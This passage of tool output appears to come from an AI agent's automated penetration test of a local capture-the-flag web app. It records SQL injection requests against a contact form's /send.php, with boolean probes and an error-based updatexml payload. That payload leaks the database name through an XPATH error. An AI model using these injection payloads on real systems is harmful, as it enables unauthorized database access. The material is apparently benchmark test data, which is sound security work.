email=alice%40example.com&fullname=Alice%27+AND+1%3D1--+-&message=test+message&phone=1234567890&subject=Hello&submit=
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-1500413092.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 10:27:42 GMT
Server: Apache/2.4.59 (Debian)
X-Powered-By: PHP/8.3.6
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 18555



<!DOCTYPE html>
<html lang="en">

<head>
   <meta charset="UTF-8" />
   <meta http-equiv="X-UA-Compatible" content="IE=edge" />
   <meta name="viewport" content="width=device-width, initial-scale=1.0" />
   <title>Contact US</title>
   <link rel="icon" href="favicon.ico">
   <link href="style.css" rel="stylesheet">
</head>

<body x-data="{ page: '404', 'darkMode': true, 'stickyMenu': false, 'navigationOpen': false, 'scrollTop': false }" x-init="
         darkMode = JSON.parse(localStorage.getItem('darkMode'));
         $watch('darkMode', value => localStorage.setItem('darkMode', JSON.stringif
Regexp Match: not found

--- Request #3 ---
URL: http://127.0.0.1:32979/send.php
Path: /send.php
HTTPS: false
Status: 200
Size: 18568 bytes
Duration: 16ms
request #3 packet (preview):
POST /send.php HTTP/1.1
Host: 127.0.0.1:32979
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 117

email=alice%40example.com&fullname=Alice%27+AND+1%3D2--+-&message=test+message&phone=1234567890&subject=Hello&submit=
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-629907432.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 10:27:42 GMT
Server: Apache/2.4.59 (Debian)
X-Powered-By: PHP/8.3.6
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 18555



<!DOCTYPE html>
<html lang="en">

<head>
   <meta charset="UTF-8" />
   <meta http-equiv="X-UA-Compatible" content="IE=edge" />
   <meta name="viewport" content="width=device-width, initial-scale=1.0" />
   <title>Contact US</title>
   <link rel="icon" href="favicon.ico">
   <link href="style.css" rel="stylesheet">
</head>

<body x-data="{ page: '404', 'darkMode': true, 'stickyMenu': false, 'navigationOpen': false, 'scrollTop': false }" x-init="
         darkMode = JSON.parse(localStorage.getItem('darkMode'));
         $watch('darkMode', value => localStorage.setItem('darkMode', JSON.stringif
Regexp Match: not found

--- Request #4 ---
URL: http://127.0.0.1:32979/send.php
Path: /send.php
HTTPS: false
Status: 200
Size: 282 bytes
Duration: 11ms
request #4 packet (preview):
POST /send.php HTTP/1.1
Host: 127.0.0.1:32979
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 181

email=alice%40example.com&fullname=Alice%27+AND+updatexml%281%2Cconcat%280x7e%2C%28SELECT+database%28%29%29%29%2C1%29--+-&message=test+message&phone=1234567890&subject=Hello&submit=
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-3854113499.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 10:27:42 GMT
Server: Apache/2.4.59 (Debian)
X-Powered-By: PHP/8.3.6
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 282

<br />
<b>Fatal error</b>:  Uncaught mysqli_sql_exception: XPATH syntax error: '~challenge' in /var/www/html/send.php:72
Stack trace:
#0 /var/www/html/send.php(72): mysqli-&gt;prepare('SELECT * FROM c...')
#1 {main}
  thrown in <b>/var/www/html/send.php</b> on line <b>72</b><br />

Regexp Match [(XPATH|~|Fatal error|syntax|RLIKE|SELECT)]:
   7 | Content-Length: 282
   8 | 
   9 | <br />
  10 > <b>Fatal error</b>:  Uncaught mysqli_sql_exception: XPATH syntax error: '~challenge' in /var/www/html/send.php:72
           ^~~~~~~~~~~~                                                                                                 
  11 | Stack trace:
  12 | #0 /var/www/html/send.php(72): mysqli-&gt;prepare('SELECT * FROM c...')
  13 | #1 {main}

Regexp Match [(XPATH|~|Fatal error|syntax|RLIKE|SELECT)]:
   7 | Content-Length: 282
   8 | 
   9 | <br />
  10 > <b>Fatal error</b>:  Uncaught mysqli_sql_exception: XPATH syntax error: '~challenge' in /var/www/html/send.php:72
                                                            ^~~~~~                                                      
  11 | Stack trace:
  12 | #0 /var/www/html/send.php(72): mysqli-&gt;prepare('SELECT * FROM c...')
  13 | #1 {main}

Regexp Match [(XPATH|~|Fatal error|syntax|RLIKE|SELECT)]:
   7 | Content-Length: 282
   8 | 
   9 | <br />
  10 > <b>Fatal error</b>:  Uncaught mysqli_sql_exception: XPATH syntax error: '~challenge' in /var/www/html/send.php:72
                                                                  ^~~~~~~                                               
  11 | Stack trace:
  12 | #0 /var/www/html/send.php(72): mysqli-&gt;prepare('SELECT * FROM c...')
  13 | #1 {main}

Regexp Match [(XPATH|~|Fatal error|syntax|RLIKE|SELECT)]:
   7 | Content-Length: 282
   8 | 
   9 | <br />
  10 > <b>Fatal error</b>:  Uncaught mysqli_sql_exception: XPATH syntax error: '~challenge' in /var/www/html/send.php:72
                                                                                 ^~                                     
  11 | Stack trace:
  12 | #0 /var/www/html/send.php(72): mysqli-&gt;prepare('SELECT * FROM c...')
  13 | #1 {main}

Regexp Match [(XPATH|~|Fatal error|syntax|RLIKE|SELECT)]:
   9 | <br />
  10 | <b>Fatal error</b>:  Uncaught mysqli_sql_exception: XPATH syntax error: '~challenge' in /var/www/html/send.php:72
  11 | Stack trace:
  12 > #0 /var/www/html/send.php(72): mysqli-&gt;prepare('SELECT * FROM c...')
                                                           ^~~~~~~            
  13 | #1 {main}
  14 |   thrown in <b>/var/www/html/send.php</b> on line <b>72</b><br />
  15 | 


=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /send.php | 200 | 18568 | 9022ms | 
2 | /send.php | 200 | 18568 | 14ms | 
3 | /send.php | 200 | 18568 | 16ms | 
4 | /send.php | 200 | 282 | 11ms | 

[info] multi-packet summary: requests=4, sent=4, responses=4, filtered=0, errors=0, status=map[200:4]


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/30_session_20261201_05c57/task_react-http12700132979get_flag_from_s-3Mru0hXv/tool_calls/8_do_http_request_sqli_time_error_probe/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/30_session_20261201_05c57/task_react-http12700132979get_flag_from_s-3Mru0hXv/tool_calls/8_do_http_request_sqli_time_error_probe/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/30_session_20261201_05c57/task_react-http12700132979get_flag_from_s-3Mru0hXv/tool_calls/8_do_http_request_sqli_time_error_probe/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/30_session_20261201_05c57/task_react-http12700132979get_flag_from_s-3Mru0hXv/tool_calls/8_do_http_request_sqli_time_error_probe/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/30_session_20261201_05c57/task_react-http12700132979get_flag_from_s-3Mru0hXv/tool_calls/8_do_http_request_sqli_time_error_probe/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/30_session_20261201_05c57/task_react-http12700132979get_flag_from_s-3Mru0hXv/tool_calls/8_do_http_request_sqli_time_error_probe/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/30_session_20261201_05c57/task_react-http12700132979get_flag_from_s-3Mru0hXv/tool_calls/8_do_http_request_sqli_time_error_probe/manifest.json)
